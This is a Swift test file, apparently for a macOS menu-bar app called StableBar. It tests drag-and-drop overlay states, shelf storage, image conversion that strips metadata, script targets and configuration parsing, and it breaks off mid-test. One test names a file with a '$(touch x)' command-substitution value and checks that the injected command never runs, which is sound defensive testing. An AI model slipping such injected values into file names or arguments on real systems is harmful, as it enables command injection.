import AppKit
import Foundation
import ImageIO
@testable import StableBar
import Testing

// MARK: State machine

private let shelf = DropSlot.target("shelf")
private let copy = DropSlot.target("copy")
private let notes = DropSlot.dockedApp("notes")

private func armed(overlay: Bool = true) -> DropZoneStateMachine {
    var zone = DropZoneStateMachine()
    _ = zone.handle(.configure(overlay: overlay))
    _ = zone.handle(.dragEntered)
    return zone
}

@Test func aDragOverTheBarOpensTheOverlayOnlyWhenItsOn() {
    var zone = DropZoneStateMachine()
    _ = zone.handle(.configure(overlay: true))
    #expect(zone.handle(.dragEntered) == [.showOverlay])
    #expect(zone.mode == .armed)
    #expect(zone.handle(.dragEntered).isEmpty)
    var off = DropZoneStateMachine()
    #expect(off.handle(.dragEntered).isEmpty)
    #expect(off.mode == .armed)
    #expect(off.handle(.dragMoved(notes)) == [.highlight(notes)])
}

@Test func theSlotUnderTheDragLightsUp() {
    var zone = armed()
    #expect(zone.handle(.dragMoved(shelf)) == [.highlight(shelf)])
    #expect(zone.handle(.dragMoved(shelf)).isEmpty)
    #expect(zone.slot == shelf)
    #expect(zone.handle(.dragMoved(copy)) == [.highlight(copy)])
    #expect(zone.handle(.dragMoved(nil)) == [.highlight(nil)])
    #expect(zone.mode == .armed)
}

@Test func aDragMovingStraightOntoAPillArmsTheZone() {
    var zone = DropZoneStateMachine()
    _ = zone.handle(.configure(overlay: true))
    #expect(zone.handle(.dragMoved(notes)) == [.showOverlay, .highlight(notes)])
}

@Test func aDragCrossingFromTheBarToTheOverlayKeepsTheZoneArmed() {
    var zone = armed()
    _ = zone.handle(.dragMoved(shelf))
    #expect(zone.handle(.dragExited) == [.highlight(nil), .startGraceTimer(seconds: DropZoneStateMachine.grace, 3)])
    #expect(zone.handle(.dragEntered).isEmpty)
    #expect(zone.handle(.graceEnded(3)).isEmpty)
    #expect(zone.mode == .armed)
}

@Test func aDragThatStaysAwayDisarmsTheZone() {
    var zone = armed()
    #expect(zone.handle(.dragExited) == [.startGraceTimer(seconds: DropZoneStateMachine.grace, 2)])
    #expect(zone.handle(.graceEnded(1)).isEmpty)
    #expect(zone.handle(.graceEnded(2)) == [.hideOverlay])
    #expect(zone.mode == .idle)
    #expect(zone.handle(.dragExited).isEmpty)
}

@Test func aDropOnASlotRunsItsTargetThenTheOverlayCloses() {
    var zone = armed()
    _ = zone.handle(.dragMoved(copy))
    #expect(zone.handle(.dropped(copy)) == [.run(copy)])
    #expect(zone.mode == .processing(copy))
    #expect(zone.handle(.dragEntered).isEmpty)
    #expect(zone.handle(.dragEnded).isEmpty)
    #expect(zone.handle(.processingFinished) == [.hideOverlay])
    #expect(zone.mode == .idle)
    #expect(zone.handle(.processingFinished).isEmpty)
}

@Test func aDropBesideTheSlotsOrACancelledDragDisarms() {
    var zone = armed()
    #expect(zone.handle(.dropped(nil)) == [.hideOverlay])
    var cancelled = armed()
    _ = cancelled.handle(.dragMoved(shelf))
    #expect(cancelled.handle(.dragEnded) == [.hideOverlay])
    var off = armed(overlay: false)
    _ = off.handle(.dragMoved(notes))
    #expect(off.handle(.dropped(notes)) == [.run(notes)])
    #expect(off.handle(.processingFinished).isEmpty)
    #expect(off.mode == .idle)
}

@Test func theShelfOpensOnlyWhileNoDragIsOverAndADragOverTheBarClosesIt() {
    var zone = DropZoneStateMachine()
    _ = zone.handle(.configure(overlay: true))
    #expect(zone.handle(.toggleShelf) == [.showShelf])
    #expect(zone.mode == .shelfOpen)
    #expect(zone.handle(.openShelf).isEmpty)
    #expect(zone.handle(.toggleShelf) == [.hideShelf])
    _ = zone.handle(.openShelf)
    #expect(zone.handle(.dragMoved(notes)) == [.hideShelf, .showOverlay, .highlight(notes)])
    #expect(zone.handle(.dropped(notes)) == [.run(notes)])
    var busy = armed()
    #expect(busy.handle(.openShelf).isEmpty)
    #expect(busy.handle(.closeShelf).isEmpty)
}

@Test func maskingHidesTheOverlayAndTheShelfUntilUnmasked() {
    var zone = armed()
    #expect(zone.handle(.mask(true)) == [.hideOverlay])
    #expect(zone.handle(.mask(true)).isEmpty)
    #expect(zone.handle(.dragEntered).isEmpty)
    #expect(zone.handle(.dragMoved(notes)).isEmpty)
    #expect(zone.handle(.openShelf).isEmpty)
    #expect(zone.handle(.dropped(notes)).isEmpty)
    #expect(zone.handle(.mask(false)).isEmpty)
    #expect(zone.mode == .idle)
    _ = zone.handle(.openShelf)
    #expect(zone.handle(.mask(true)) == [.hideShelf])
    var fresh = DropZoneStateMachine()
    #expect(fresh.handle(.mask(false)).isEmpty)
}

@Test func aClickOutsideClosesTheShelfButADragFromThereKeepsItOpen() {
    var zone = DropZoneStateMachine()
    _ = zone.handle(.openShelf)
    #expect(zone.handle(.pressedOutside(CGPoint(x: 10, y: 10))).isEmpty)
    #expect(zone.handle(.releasedOutside(CGPoint(x: 80, y: 40))).isEmpty)
    #expect(zone.handle(.releasedOutside(CGPoint(x: 80, y: 40))).isEmpty)
    #expect(zone.mode == .shelfOpen)
    _ = zone.handle(.pressedOutside(CGPoint(x: 10, y: 10)))
    #expect(zone.handle(.releasedOutside(CGPoint(x: 12, y: 11))) == [.hideShelf])
    #expect(zone.mode == .idle)
    // A press from before the shelf opened can't close it.
    _ = zone.handle(.pressedOutside(CGPoint(x: 10, y: 10)))
    _ = zone.handle(.openShelf)
    #expect(zone.handle(.releasedOutside(CGPoint(x: 10, y: 10))).isEmpty)
}

@Test func onlyTheDropRunningWhenMaskedEndsItAfterUnmasking() {
    var zone = armed()
    _ = zone.handle(.dragMoved(copy))
    _ = zone.handle(.dropped(copy))
    #expect(zone.handle(.mask(true)) == [.hideOverlay])
    #expect(zone.handle(.mask(false)).isEmpty)
    #expect(zone.mode == .processing(copy))
    #expect(zone.handle(.dragEntered).isEmpty)
    #expect(zone.handle(.processingFinished).isEmpty)
    #expect(zone.mode == .idle)

    var finished = armed()
    _ = finished.handle(.dragMoved(copy))
    _ = finished.handle(.dropped(copy))
    _ = finished.handle(.mask(true))
    #expect(finished.handle(.processingFinished).isEmpty)
    _ = finished.handle(.mask(false))
    #expect(finished.mode == .idle)
    #expect(finished.handle(.dragEntered) == [.showOverlay])
}

@Test func turningTheOverlayOffHidesItAtOnce() {
    var zone = armed()
    #expect(zone.handle(.configure(overlay: false)) == [.hideOverlay])
    #expect(zone.handle(.configure(overlay: false)).isEmpty)
    #expect(zone.handle(.dragEnded).isEmpty)
}

// MARK: Approach

private func ready(overlay: Bool = true) -> DropZoneStateMachine {
    var zone = DropZoneStateMachine()
    _ = zone.handle(.configure(overlay: overlay))
    return zone
}

/// The proximity of the one bulge `effects` asks for.
private func proximity(_ effects: [DropZoneStateMachine.Effect]) -> Double? {
    guard effects.count == 1, case let .bulge(proximity) = effects[0] else { return nil }
    return proximity
}

@Test func aDragNearingTheBarSwellsItMoreAsItNears() throws {
    var zone = ready()
    let far = try #require(proximity(zone.handle(.dragApproached(distance: 120))))
    #expect(abs(far - 0.2) < 1e-9)
    let near = try #require(proximity(zone.handle(.dragApproached(distance: 30))))
    #expect(abs(near - 0.8) < 1e-9)
    #expect(zone.bulging)
}

@Test func aDragFarAwayOrOverTheBarDoesntSwellIt() {
    var zone = ready()
    #expect(zone.handle(.dragApproached(distance: DropZoneStateMachine.approachReach)).isEmpty)
    #expect(zone.handle(.dragApproached(distance: 0)).isEmpty)
    #expect(zone.handle(.dragApproached(distance: -12)).isEmpty)
    #expect(!zone.bulging)
}

@Test func theBulgeFlattensOnceWhenTheDragGoesAway() {
    var zone = ready()
    _ = zone.handle(.dragApproached(distance: 60))
    #expect(zone.handle(.dragApproached(distance: 400)) == [.flattenBulge])
    #expect(zone.handle(.dragWentAway).isEmpty)
    _ = zone.handle(.dragApproached(distance: 60))
    #expect(zone.handle(.dragWentAway) == [.flattenBulge])
    #expect(zone.handle(.dragWentAway).isEmpty)
    #expect(!zone.bulging)
}

@Test func noBulgeWhenTheZoneIsOffMaskedOrTheShelfIsOpen() {
    var off = ready(overlay: false)
    #expect(off.handle(.dragApproached(distance: 60)).isEmpty)
    var masked = ready()
    _ = masked.handle(.mask(true))
    #expect(masked.handle(.dragApproached(distance: 60)).isEmpty)
    var open = ready()
    _ = open.handle(.openShelf)
    #expect(open.handle(.dragApproached(distance: 60)).isEmpty)

    var turnedOff = ready()
    _ = turnedOff.handle(.dragApproached(distance: 60))
    #expect(turnedOff.handle(.configure(overlay: false)) == [.flattenBulge])
    var maskedLater = ready()
    _ = maskedLater.handle(.dragApproached(distance: 60))
    #expect(maskedLater.handle(.mask(true)) == [.flattenBulge])
    var openedLater = ready()
    _ = openedLater.handle(.dragApproached(distance: 60))
    #expect(openedLater.handle(.openShelf) == [.flattenBulge, .showShelf])
}

@Test func armingTheZoneFlattensTheBulge() {
    var zone = ready()
    _ = zone.handle(.dragApproached(distance: 10))
    #expect(zone.handle(.dragEntered) == [.flattenBulge, .showOverlay])
    #expect(zone.handle(.dragApproached(distance: 10)).isEmpty)
    #expect(!zone.bulging)
}

@Test func theOverlaysSlotsSitInARow() {
    #expect(DropZoneLayout.size(slots: 3) == CGSize(width: 10 * 2 + 3 * 92 + 2 * 8, height: 96))
    #expect(DropZoneLayout.frame(ofSlot: 1) == CGRect(x: 110, y: 10, width: 92, height: 76))
    #expect(DropZoneLayout.slot(at: CGPoint(x: 120, y: 40), slots: 3) == 1)
    #expect(DropZoneLayout.slot(at: CGPoint(x: 105, y: 40), slots: 3) == nil)
    #expect(DropZoneLayout.slot(at: CGPoint(x: 120, y: 40), slots: 1) == nil)
}

@Test func aShelfDropMorphsTheOverlayIntoTheOpenShelfAndTucksIntoAnEdgeTabWithoutAWidget() {
    var zone = armed()
    _ = zone.handle(.dragMoved(shelf))
    #expect(zone.handle(.dropped(shelf)) == [.run(shelf)])
    #expect(zone.handle(.shelfItemsChanged(true)).isEmpty)
    #expect(zone.handle(.shelfDropFinished) == [.showDroppedShelf(fromOverlay: true)])
    #expect(zone.mode == .shelfOpen && !zone.edgeTabOut)

    // Clicking outside tucks the shelf into the bar-edge tab while items remain.
    _ = zone.handle(.pressedOutside(CGPoint(x: 20, y: 20)))
    #expect(zone.handle(.releasedOutside(CGPoint(x: 21, y: 20))) == [.hideShelf, .showEdgeTab])
    #expect(zone.mode == .idle && zone.edgeTabOut)

    // Clicking the edge tab reopens the shelf and hides the tab.
    #expect(zone.handle(.openShelf) == [.showShelf, .hideEdgeTab])
    #expect(zone.mode == .shelfOpen && !zone.edgeTabOut)
    #expect(zone.handle(.closeShelf) == [.hideShelf, .showEdgeTab])

    // Starting another drag over the bar replaces the edge tab with the overlay, and cancelling brings the tab back.
    #expect(zone.handle(.dragEntered) == [.showOverlay, .hideEdgeTab])
    #expect(!zone.edgeTabOut)
    let exitEffects = zone.handle(.dragExited)
    guard case let .startGraceTimer(_, timer)? = exitEffects.last else { Issue.record("Missing grace timer"); return }
    #expect(zone.handle(.graceEnded(timer)) == [.hideOverlay, .showEdgeTab])
    #expect(zone.edgeTabOut)

    // Clearing the shelf removes the edge tab.
    #expect(zone.handle(.shelfItemsChanged(false)) == [.hideEdgeTab])
    #expect(!zone.edgeTabOut)
}

@Test func aDropOnTheEdgeTabAfterCrossingTheBarStillOpensTheShelf() {
    // The drag armed the zone on its way to the tab; the tab's drop ends it before adding, as DropZone does.
    var zone = armed()
    _ = zone.handle(.dragExited)
    #expect(zone.handle(.dragEnded) == [.hideOverlay])
    _ = zone.handle(.shelfItemsChanged(true))
    #expect(zone.handle(.openShelf) == [.showShelf, .hideEdgeTab])
    #expect(zone.mode == .shelfOpen)
}

@Test func anEdgeTabDropThatFinishesDuringANewerDragOpensTheShelfOnceThatDragEnds() {
    var zone = DropZoneStateMachine()
    _ = zone.handle(.configure(overlay: true))
    _ = zone.handle(.shelfItemsChanged(true))
    _ = zone.handle(.dragEntered)
    #expect(zone.handle(.edgeTabDropAdded).isEmpty)
    #expect(zone.handle(.dragEnded) == [.hideOverlay, .showShelf])
    #expect(zone.mode == .shelfOpen)

    // Masking drops the waiting opening.
    _ = zone.handle(.closeShelf)
    _ = zone.handle(.dragEntered)
    _ = zone.handle(.edgeTabDropAdded)
    _ = zone.handle(.mask(true))
    _ = zone.handle(.mask(false))
    _ = zone.handle(.dragEntered)
    #expect(!zone.handle(.dragEnded).contains(.showShelf))
}

@Test func aShelfWidgetSuppressesTheEdgeTabAndRemovingItBringsItBack() {
    var zone = armed(overlay: false)
    _ = zone.handle(.shelfWidgetChanged(true))
    _ = zone.handle(.dragMoved(shelf))
    _ = zone.handle(.dropped(shelf))
    _ = zone.handle(.shelfItemsChanged(true))
    #expect(zone.handle(.shelfDropFinished) == [.showDroppedShelf(fromOverlay: false)])
    #expect(zone.handle(.closeShelf) == [.hideShelf])
    #expect(!zone.edgeTabOut)

    // Removing the Shelf widget while items wait reveals the edge tab; adding it back hides the tab.
    #expect(zone.handle(.shelfWidgetChanged(false)) == [.showEdgeTab])
    #expect(zone.edgeTabOut)
    #expect(zone.handle(.shelfWidgetChanged(true)) == [.hideEdgeTab])
    #expect(!zone.edgeTabOut)
}

@Test func maskingHidesTheEdgeTabAndUnmaskingRestoresIt() {
    var zone = DropZoneStateMachine()
    #expect(zone.handle(.shelfItemsChanged(true)) == [.showEdgeTab])
    #expect(zone.handle(.mask(true)) == [.hideEdgeTab])
    #expect(zone.mode == .masked && !zone.edgeTabOut)
    #expect(zone.handle(.mask(false)) == [.showEdgeTab])
    #expect(zone.mode == .idle && zone.edgeTabOut)

    // A shelf drop that finishes while masked doesn't pop open the shelf; unmasking quietly shows the tab.
    var maskedDrop = armed()
    _ = maskedDrop.handle(.dragMoved(shelf))
    _ = maskedDrop.handle(.dropped(shelf))
    _ = maskedDrop.handle(.shelfItemsChanged(true))
    #expect(maskedDrop.handle(.mask(true)) == [.hideOverlay])
    #expect(maskedDrop.handle(.shelfDropFinished).isEmpty)
    #expect(maskedDrop.handle(.mask(false)) == [.showEdgeTab])
    #expect(maskedDrop.mode == .idle && maskedDrop.edgeTabOut)
}

@Test func theEdgeTabAdaptsToNotchedFlatFloatingAndBottomBars() {
    let screen = CGRect(x: 0, y: 0, width: 1512, height: 982)
    let visible = CGRect(x: 0, y: 0, width: 1512, height: 945)

    // Notched top bar: matches the hardware notch width and starts at screen top so it fuses with the notch.
    let notchedBar = CGRect(x: 0, y: 942, width: 1512, height: 40)
    let notched = DropShelfEdgeTabLayout.place(
        size: CGSize(width: 54, height: 26), screenFrame: screen, visibleFrame: visible,
        barFrame: notchedBar, notch: 663.5...848.5, notchHeight: 32, barIsFloating: false
    )
    #expect(notched.style == .underNotch && !notched.atBottom)
    #expect(notched.frame.width == 185)
    #expect(abs(notched.frame.midX - 756) <= 1)
    #expect(notched.frame.maxY == screen.maxY)
    #expect(notched.frame.height == 32 + DropShelfEdgeTabLayout.height)
    #expect(notched.topInset == 32)

    // Flat top bar: flush against bar bottom and centered horizontally.
    let flatBar = CGRect(x: 0, y: 948, width: 1512, height: 34)
    let flat = DropShelfEdgeTabLayout.place(
        size: CGSize(width: 96, height: 26), screenFrame: screen, visibleFrame: visible,
        barFrame: flatBar, notch: nil, notchHeight: 0, barIsFloating: false
    )
    #expect(flat.style == .topAttached && !flat.atBottom)
    #expect(flat.frame.width == 96)
    #expect(abs(flat.frame.midX - screen.midX) <= 1)
    #expect(flat.frame.maxY == flatBar.minY)

    // Floating / island top bar: detached pill centered with floatingGap below bar.
    let islandBar = CGRect(x: 0, y: 942, width: 1512, height: 34)
    let floating = DropShelfEdgeTabLayout.place(
        size: CGSize(width: 54, height: 26), screenFrame: screen, visibleFrame: visible,
        barFrame: islandBar, notch: nil, notchHeight: 0, barIsFloating: true
    )
    #expect(floating.style == .floating && !floating.atBottom)
    #expect(abs(floating.frame.midX - screen.midX) <= 1)
    #expect(floating.frame.maxY == islandBar.minY - DropShelfEdgeTabLayout.floatingGap)

    // Bottom bar: flush above the bar, centered.
    let bottomBar = CGRect(x: 0, y: 0, width: 1512, height: 34)
    let bottom = DropShelfEdgeTabLayout.place(
        size: CGSize(width: 54, height: 26), screenFrame: screen, visibleFrame: visible,
        barFrame: bottomBar, notch: nil, notchHeight: 0, barIsFloating: false
    )
    #expect(bottom.style == .bottomAttached && bottom.atBottom)
    #expect(abs(bottom.frame.midX - screen.midX) <= 1)
    #expect(bottom.frame.minY == bottomBar.maxY)

    // Floating bottom bar: detached pill above the bar, centered.
    let floatingBottom = DropShelfEdgeTabLayout.place(
        size: CGSize(width: 54, height: 26), screenFrame: screen, visibleFrame: visible,
        barFrame: CGRect(x: 0, y: 6, width: 1512, height: 34), notch: nil, notchHeight: 0, barIsFloating: true
    )
    #expect(floatingBottom.style == .floating && floatingBottom.atBottom)
    #expect(abs(floatingBottom.frame.midX - screen.midX) <= 1)
    #expect(floatingBottom.frame.minY == 40 + DropShelfEdgeTabLayout.floatingGap)
}

@MainActor @Test func theShelfPanelHeightGrowsWithItemsUpToItsCap() {
    #expect(DropShelfPanel.size(itemCount: 0).height == DropShelfPanel.emptyHeight)
    let one = DropShelfPanel.size(itemCount: 1).height
    let three = DropShelfPanel.size(itemCount: 3).height
    let many = DropShelfPanel.size(itemCount: 20).height
    #expect(one < three && three < many)
    #expect(many == DropShelfPanel.maxHeight)
}

// MARK: Payloads and targets

private let photo = URL(filePath: "/tmp/a photo.JPG")
private let report = URL(filePath: "/tmp/report.pdf")
private let clip = URL(filePath: "/tmp/clip.mp4")

@Test func eachTargetTakesWhatItCanUse() {
    let files = DropPayload(files: [photo, report, clip])
    let text = DropPayload(text: "hello")
    let link = DropPayload(links: [URL(string: "https://example.com")!])
    #expect(files.imageFiles == [photo])
    for target in DropTarget.BuiltIn.allCases.map(DropTarget.builtIn) { #expect(files.accepts(target), "\(target)") }
    #expect(!text.accepts(.builtIn(.image)) && !text.accepts(.builtIn(.airDrop)) && text.accepts(.builtIn(.copy)))
    #expect(link.accepts(.builtIn(.airDrop)) && !link.accepts(.builtIn(.image)))
    #expect(DropPayload(imageData: Data([1])).accepts(.builtIn(.image)))
    #expect(!DropPayload().accepts(.builtIn(.shelf)))
    #expect(DropPayload(links: [URL(string: "https://a.b")!], text: "c").textLines == "https://a.b\nc")
}

@Test func aScriptTakesTheFilesOfItsTypesOrExtensions() {
    let payload = DropPayload(files: [photo, report])
    let images = DropScript(id: "images", title: "Images", command: "true", types: ["public.image"])
    let pdfs = DropScript(id: "pdfs", title: "PDFs", command: "true", extensions: ["pdf"])
    let any = DropScript(id: "any", title: "Any", command: "true")
    #expect(payload.matching(images) == [photo])
    #expect(payload.matching(pdfs) == [report])
    #expect(payload.matching(any) == [photo, report])
    #expect(!DropPayload(files: [report]).accepts(.script(images)))
    #expect(DropPayload(text: "x").accepts(.script(any)))
    #expect(!DropPayload(imageData: Data([1])).accepts(.script(any)))
    #expect(!DropPayload(text: "x").accepts(.script(pdfs)))
}

@Test func aConvertedImageGoesBesideItsOriginalUnderAFreeName() {
    let taken: Set<String> = ["/tmp/a photo optimized.jpg", "/tmp/a photo optimized 2.jpg"]
    #expect(DropImageNaming.output(for: photo, format: .jpeg) { taken.contains($0.path) }.path == "/tmp/a photo optimized 3.jpg")
    #expect(DropImageNaming.output(for: photo, format: .png) { _ in false }.path == "/tmp/a photo optimized.png")
    #expect(DropImageNaming.fitted(CGSize(width: 4000, height: 3000), maxSize: 1000) == CGSize(width: 1000, height: 750))
    #expect(DropImageNaming.fitted(CGSize(width: 400, height: 300), maxSize: 1000) == CGSize(width: 400, height: 300))
    #expect(DropImageNaming.fitted(CGSize(width: 400, height: 300), maxSize: nil) == CGSize(width: 400, height: 300))
}

@Test func convertingAnImageShrinksItAndDropsItsMetadata() throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
    defer { try? FileManager.default.removeItem(at: folder) }
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    let source = folder.appending(path: "photo.jpg")
    let context = try #require(CGContext(data: nil, width: 400, height: 200, bitsPerComponent: 8, bytesPerRow: 0,
                                         space: CGColorSpaceCreateDeviceRGB(), bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue))
    context.setFillColor(CGColor(red: 1, green: 0, blue: 0, alpha: 1))
    context.fill(CGRect(x: 0, y: 0, width: 400, height: 200))
    let image = try #require(context.makeImage())
    let destination = try #require(CGImageDestinationCreateWithURL(source as CFURL, "public.jpeg" as CFString, 1, nil))
    let metadata: [CFString: Any] = [kCGImagePropertyGPSDictionary: [kCGImagePropertyGPSLatitude: 46.5, kCGImagePropertyGPSLongitude: 6.6],
                                     kCGImagePropertyExifDictionary: [kCGImagePropertyExifUserComment: "secret"]]
    CGImageDestinationAddImage(destination, image, metadata as CFDictionary)
    #expect(CGImageDestinationFinalize(destination))
    let original = try #require(CGImageSourceCreateWithURL(source as CFURL, nil))
    let before = CGImageSourceCopyPropertiesAtIndex(original, 0, nil) as? [CFString: Any]
    #expect(before?[kCGImagePropertyGPSDictionary] != nil)

    let output = folder.appending(path: "photo optimized.png")
    try DropImageConverter.convert(source, to: output, settings: DropImageSettings(format: .png, maxSize: 100))
    let converted = try #require(CGImageSourceCreateWithURL(output as CFURL, nil))
    let after = try #require(CGImageSourceCopyPropertiesAtIndex(converted, 0, nil) as? [CFString: Any])
    #expect(after[kCGImagePropertyPixelWidth] as? Int == 100)
    #expect(after[kCGImagePropertyPixelHeight] as? Int == 50)
    #expect(after[kCGImagePropertyGPSDictionary] == nil)
    #expect((after[kCGImagePropertyExifDictionary] as? [CFString: Any])?[kCGImagePropertyExifUserComment] == nil)
    #expect(DropImageConverter.canWrite(.png) && DropImageConverter.canWrite(.jpeg))
}

@Test func aConvertedImageNeverReplacesAFileOfTheSameName() throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
    defer { try? FileManager.default.removeItem(at: folder) }
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    let taken = folder.appending(path: "photo optimized.png")
    try Data("mine".utf8).write(to: taken)
    let output = try DropImageConverter.write(beside: folder.appending(path: "photo.jpg"), format: .png) {
        try Data("new".utf8).write(to: $0)
    }
    #expect(output.lastPathComponent == "photo optimized 2.png")
    #expect(try String(contentsOf: taken, encoding: .utf8) == "mine")
    #expect(try String(contentsOf: output, encoding: .utf8) == "new")
    #expect(try FileManager.default.contentsOfDirectory(atPath: folder.path).sorted() == ["photo optimized 2.png", "photo optimized.png"])
}

@Test func aScriptGetsTheDroppedPathsWholeAndTheText() async throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
    defer { try? FileManager.default.removeItem(at: folder) }
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    let log = folder.appending(path: "log.txt")
    let odd = folder.appending(path: "it's a \"file\" $(touch x).txt")
    let script = DropScript(id: "log", title: "Log", command: "for f in \"$@\"; do printf '%s\\n' \"$f\" >> '\(log.path)'; done; printf '%s' \"$STABLEBAR_DROP_TEXT\" >> '\(log.path)'")
    try await DropPipes.run(script, payload: DropPayload(files: [odd], links: [URL(string: "https://example.com")!]))
    #expect(try String(contentsOf: log, encoding: .utf8) == odd.path + "\nhttps://example.com")
    #expect(!FileManager.default.fileExists(atPath: folder.appending(path: "x").path))
}

// MARK: Shelf

@MainActor @Test func theShelfKeepsTheNewestFirstWithoutDuplicates() {
    let store = DropShelfStore(folder: FileManager.default.temporaryDirectory.appending(path: UUID().uuidString))
    store.add(DropShelfStore.items(for: DropPayload(files: [photo], text: "note"), imageFile: nil))
    #expect(store.items.map(\.content) == [.text("note"), .file(photo)])
    store.add([ShelfItem(.file(photo)), ShelfItem(.link(URL(string: "https://example.com/a")!))])
    #expect(store.items.map(\.title) == ["example.com", "note", "a photo.JPG"])
    store.add([ShelfItem(.text("twice")), ShelfItem(.text("twice"))])
    #expect(store.items.map(\.title) == ["twice", "example.com", "note", "a photo.JPG"])
    store.add((0..<60).map { ShelfItem(.text("item \($0)")) })
    #expect(store.items.count == DropShelfStore.limit)
    #expect(store.items.first?.title == "item 59")
    store.remove(store.items[0].id)
    #expect(store.items.first?.title == "item 58")
    store.setMasked(true)
    #expect(store.isMasked)
    store.clear()
    #expect(store.items.isEmpty)
}

@MainActor @Test func anItemAlreadyOnTheShelfTakesTheDetailOfOneAddedAgain() throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
    try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
    defer { try? FileManager.default.removeItem(at: folder) }
    let video = folder.appending(path: "video hd1080.mp4"), original = folder.appending(path: "video.mp4")
    try Data("video".utf8).write(to: video)
    func makeStore() -> DropShelfStore {
        DropShelfStore(folder: folder.appending(path: "shelf"), persistenceFolder: folder.appending(path: "saved"))
    }
    let store = makeStore()
    store.add([ShelfItem(.text("note")), ShelfItem(.file(video), isPinned: true, badge: "-44%", detail: "2 MB → 1 MB", sourceURL: original)])
    var expected = store.items

    store.add([ShelfItem(.file(video), detail: "1 MB · already compact")])

    expected[0].detail = "1 MB · already compact"
    #expect(store.items == expected, "Everything else about it stays")
    store.add([ShelfItem(.file(video))])
    #expect(store.items == expected, "Dropping it again says nothing new about it")
    let relaunched = makeStore()
    relaunched.loadPersistedPinnedIfNeeded()
    #expect(relaunched.items.map(\.detail) == ["1 MB · already compact"])
}

@MainActor @Test func theShelfStoreReportsWhenItsEmptinessChanges() {
    let store = DropShelfStore(folder: FileManager.default.temporaryDirectory.appending(path: UUID().uuidString))
    var updates: [Bool] = []
    store.onItemsChange = { updates.append($0) }
    store.add([ShelfItem(.text("first"))])
    let id = store.items[0].id
    store.remove(id)
    store.add([ShelfItem(.text("second"))])
    store.clear()
    #expect(updates == [true, false, true, false])
}

@MainActor @Test func anImageWithoutAFileGetsOneThatClearingDeletes() async throws {
    let folder = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
    defer { try? FileManager.default.removeItem(at: folder) }
    let store = DropShelfStore(folder: folder)
    let image = NSImage(size: NSSize(width: 4, height: 4), flipped: false) { rect in
        NSColor.red.setFill()
        rect.fill()
        return true
    }
    let tiff = try #require(image.tiffRepresentation)
    try await store.add(DropPayload(imageData: tiff))
    guard case let .file(url)? = store.items.first?.content else { Issue.record("No file"); return }
    #expect(url.deletingLastPathComponent().standardizedFileURL == folder.standardizedFileURL)
    #expect(FileManager.default.fileExists(atPath: url.path))
    let outside = folder.deletingLastPathComponent().appending(path: "\(UUID().uuidString).txt")
    try Data("keep".utf8).write(to: outside)
    defer { try? FileManager.default.removeItem(at: outside) }
    store.add([ShelfItem(.file(outside))])
    // Even a user-owned file sitting inside the shelf's temp folder must not be deleted unless StableBar created it.
    let unownedInFolder = folder.appending(path: "user-owned.txt")
    try Data("mine".utf8).write(to: unownedInFolder)
    store.add([ShelfItem(.file(unownedInFolder))])
    store.clear()
    #expect(!FileManager.default.fileExists(atPath: url.path))
    #expect(FileManager.default.fileExists(atPath: outside.path))
    #expect(FileManager.default.fileExists(atPath: unownedInFolder.path))
}

@MainActor @Test func anImageTheShelfCantWriteFailsTheDrop() async throws {
    let file = FileManager.default.temporaryDirectory.appending(path: UUID().uuidString)
    try Data("not a folder".utf8).write(to: file)
    defer { try? FileManager.default.removeItem(at: file) }
    let store = DropShelfStore(folder: file.appending(path: "shelf"))
    await #expect(throws: (any Error).self) { try await store.add(DropPayload(imageData: Data([1]))) }
    #expect(store.items.isEmpty)
}

@Test func easeInOutCubicIsMonotonicAndSymmetric() {
    #expect(easeInOutCubic(0) == 0)
    #expect(easeInOutCubic(0.5) == 0.5)
    #expect(easeInOutCubic(1) == 1)
    #expect(easeInOutCubic(0.25) < 0.25)
    #expect(easeInOutCubic(0.75) > 0.75)
    #expect(abs(easeInOutCubic(0.25) + easeInOutCubic(0.75) - 1) < 0.0001)
}

// MARK: Configuration and commands

@Test func theDropZoneDecodesItsTargetsAndImageSettings() throws {
    let configuration = try JSONDecoder().decode(Configuration.self, from: Data(#"""
    {"dropZone":{"enabled":true,"targets":["shelf","image",{"id":"ocr","title":"Read Text","symbol":"text.viewfinder",
       "command":"ocr \"$@\"","types":["public.image"],"extensions":[".PDF"]}],"image":{"format":"webp","quality":0.6,"maxSize":2000}},
     "widgets":[{"id":"shelf","type":"dropShelf","position":"right"}]}
    """#.utf8))
    let zone = configuration.dropZone
    #expect(zone.enabled)
    #expect(zone.targets.map(\.id) == ["shelf", "image", "ocr"])
    guard case let .script(script) = zone.targets[2] else { Issue.record("Not a script"); return }
    #expect(script.extensions == ["pdf"] && script.types == ["public.image"] && script.symbol == "text.viewfinder")
    #expect(zone.image == DropImageSettings(format: .webp, quality: 0.6, maxSize: 2000))
    #expect(configuration.widgets[0].content == .dropShelf)
    let defaults = try JSONDecoder().decode(Configuration.self, from: Data(#"{"widgets":[]}"#.utf8)).dropZone
    #expect(!defaults.enabled && defaults.targets.map(\.id) == ["shelf", "removeBackground", "reducePDF", "extractText", "compressVideo", "image", "zip", "copy", "share", "airDrop"] && defaults.image == DropImageSettings())
}

@Test func theDropZoneRefusesWhatItCantUse() {
    for zone in [#"{"targets":["trash"]}"#, #"{"targets":[]}"#, #"{"targets":["copy","copy"]}"#,
                 #"{"targets":[{"id":"shelf","title":"S","command":"x"}]}"#, #"{"targets":[{"id":"a","title":"A","command":" "}]}"#,
                 #"{"targets":[{"id":"a","title":"A"}]}"#, #"{"image":{"quality":0}}"#, #"{"image":{"maxSize":5}}"#,
                 #"{"image":{"format":"gif"}}"#, #"{"color":"red"}"#] {
        #expect(throws: (any Error).self, "\(zone)") {
            try JSONDecoder().decode(Configuration.self, from: Data(#"{"widgets":[],"dropZone":\#(zone)}"#.utf8))
        }
    }
}

@Test func anImageEditKeepsTheOtherImageSettings() throws {
    var ids: [String] = []
    let root: [String: ConfigurationValue] = ["dropZone": .object(["image": .object(["quality": .number(0.5)])])]
